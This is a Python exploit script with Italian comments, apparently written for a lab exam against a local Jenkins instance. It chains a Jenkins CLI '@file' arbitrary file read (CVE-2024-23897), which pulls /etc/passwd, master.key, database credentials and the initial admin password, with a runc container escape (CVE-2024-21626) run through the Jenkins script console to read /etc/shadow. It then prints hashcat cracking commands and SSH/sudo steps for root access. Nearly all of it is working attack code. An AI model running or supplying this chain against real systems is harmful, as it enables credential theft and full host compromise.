#!/usr/bin/env python3
# CVE-2024-23897 + CVE-2024-21626

import os, subprocess, sys, requests

TARGET  = "http://localhost:8080"
CLI_JAR = r"C:\Users\jonat\Documents\ESAME\jenkins-cli.jar"

# ─── Download jenkins-cli.jar (pubblico, no auth) ────────────────────────────
def scarica_jar():
    if os.path.exists(CLI_JAR):
        return True
    print("[*] Scarico jenkins-cli.jar...")
    r = requests.get(f"{TARGET}/jnlpJars/jenkins-cli.jar", stream=True, timeout=15)
    if r.status_code != 200:
        print(f"[-] Download fallito: HTTP {r.status_code}"); return False
    with open(CLI_JAR, 'wb') as f:
        for chunk in r.iter_content(8192): f.write(chunk)
    print("[+] jenkins-cli.jar scaricato"); return True

# ─── CVE-2024-23897 — args4j @file expansion ─────────────────────────────────
# Payload: @/percorso/file
# args4j espande @ leggendo il file prima di qualsiasi controllo di autenticazione
def leggi_file(path):
    result = subprocess.run(
        ["java", "-jar", CLI_JAR, "-s", TARGET, "who-am-i", f"@{path}"],
        capture_output=True, text=True, encoding="utf-8", errors="replace"
    )
    for riga in (result.stdout + result.stderr).splitlines():
        if "No argument is allowed:" in riga:
            return riga.split("No argument is allowed:")[1].strip()
    return None

def fase1_file_read():
    print("\n── CVE-2024-23897 — Arbitrary File Read ─────────────────────────────")
    for label, path in [
        ("/etc/passwd",          "/etc/passwd"),
        ("db_credentials",       "/var/jenkins_home/secrets/db_credentials"),
        ("master.key",           "/var/jenkins_home/secrets/master.key"),
        ("initialAdminPassword", "/var/jenkins_home/secrets/initialAdminPassword"),
    ]:
        val = leggi_file(path)
        trunc = val[:80] + "..." if val and len(val) > 80 else val
        print(f"[+] {label}: {trunc}" if val else f"[-] {label}: non leggibile")
    return leggi_file("/var/jenkins_home/secrets/initialAdminPassword")

# ─── CVE-2024-21626 — runc fd leak → container escape ────────────────────────
# Payload: -w /proc/self/fd/7
def fase2_container_escape():
    print("\n── CVE-2024-21626 — runc fd leak → filesystem host ─────────────────")
    print(f"\nApri {TARGET}/script e incolla:\n")
    print(
        'def proc = ["/usr/bin/docker", "run", "--rm", "-w", "/proc/self/fd/7", "alpine", "sh", "-c",\n'
        '            "cd ../../../../../../../ && cat etc/shadow"].execute()\n'
        'def stdout = new StringBuffer()\n'
        'def stderr  = new StringBuffer()\n'
        'proc.consumeProcessOutput(stdout, stderr)\n'
        'proc.waitForOrKill(15000)\n'
        'println("STDOUT: " + stdout.toString())\n'
        'println("STDERR: " + stderr.toString())'
    )

    shadow_line = input("\nIncolla riga di /etc/shadow (es. vboxuser:$6$...): ").strip()
    if not shadow_line or ':' not in shadow_line:
        print("[-] Riga non valida"); return

    username = shadow_line.split(':')[0]
    hash_pw  = shadow_line.split(':')[1]
    if hash_pw in ('*', '!', '!!', ''):
        print(f"[-] {username} non ha password crackabile"); return

    if   hash_pw.startswith('$6$'): mode, tipo = 1800, "SHA-512"
    elif hash_pw.startswith('$5$'): mode, tipo = 7400, "SHA-256"
    elif hash_pw.startswith('$1$'): mode, tipo =  500, "MD5"
    else:                           mode, tipo = 1800, "SHA-512 (default)"

    print(f"\n[+] Utente : {username}  |  Hash : {tipo}  |  Mode : {mode}")
    print(f"\n    echo '{hash_pw}' > /tmp/hash.txt")
    print(f"    hashcat -m {mode} -a 0 /tmp/hash.txt /usr/share/wordlists/rockyou.txt")

    pw = input("\nPassword trovata (lascia vuoto per saltare): ").strip()
    if pw:
        print(f"\n[+] Accesso host:")
        print(f"    ssh {username}@127.0.0.1 -p 2222")
        print(f"    password: {pw}")
        print(f"    sudo su  →  root")

# ─── MAIN ────────────────────────────────────────────────────────────────────
def main():
    if not scarica_jar():
        sys.exit(1)

    password = fase1_file_read()
    if not password:
        print("[-] initialAdminPassword non ottenuta"); sys.exit(1)

    print(f"\n[+] Password admin Jenkins: {password}")

    if input("\nProcedere con container escape CVE-2024-21626? (s/n): ").strip().lower() == 's':
        fase2_container_escape()

if __name__ == "__main__":
    main()